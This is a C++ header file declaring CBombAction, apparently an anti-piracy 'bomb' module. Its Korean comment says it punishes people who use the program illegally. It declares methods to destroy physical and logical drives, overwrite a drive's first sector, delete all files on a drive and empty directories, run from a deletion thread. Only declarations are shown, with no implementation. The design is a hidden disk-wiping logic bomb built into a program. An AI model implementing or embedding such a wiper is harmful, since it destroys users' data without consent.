//******************************************************************************/
//*  Program : BombAction.h
//*  Purpose : 
//*				Good Luck!!!
//*  Compile : Microsoft Visual C++ 2008										
//*  Version : 01.00.00															
//* -----------------------------------------------------------------------------
//*	Change History																
//*	Rev		Date			Reason												
//*	Rev.01	2016-02-24		New				CGC
//*							프로그람을 비법으로 리용하는 놈들에게 폭탄을 먹인다.
//*																				
//*																				
//******************************************************************************/


#pragma once



#define		LD_RESET_BLOCK		255
#define		LD_DIRTY_SIZE		5555

class CBombAction
{
public:

	CBombAction(void);
	~CBombAction(void);

public:
	virtual void	DestroyPhisicalDrive();
	virtual void	DestroyLogicalDrive();
	virtual void	DestroyFiles();
	virtual BOOL	NotifyBombStart(TCHAR *szCard);

protected:
	struct ST_THREAD_PARAM
	{
		CBombAction*	pBomb;
		DWORD			dwParam;
	};

	static	DWORD WINAPI MainDeleteFunc(void * threadPtr);
	
private:
	//. 구동기의 조작과 관련된 함수들
	virtual HANDLE	GetNextPhysicalDrive(int nHardNum);
	virtual HANDLE	GetNextLogicalDrive();
	virtual CString GetNextLogicalDriveString();
	virtual BOOL	WriteFirstSecter( HANDLE hHard );
	virtual HANDLE	GetDriveHandle( CString strDriverPath );
	

	//. 파일의 지우기와 관련된 함수들.
	virtual BOOL	DeleteAllFiles(CString strDrive);
	virtual void	EmptyDirectory(LPCTSTR folderPath);
	virtual void	ResetFile(LPCTSTR lpszFile);

	BOOL	m_bDoneBomb1;
	BOOL	m_bDoneBomb2;
	BOOL	m_bDoneBomb3;
};


extern CBombAction&		GetBombAction();

//.EOF
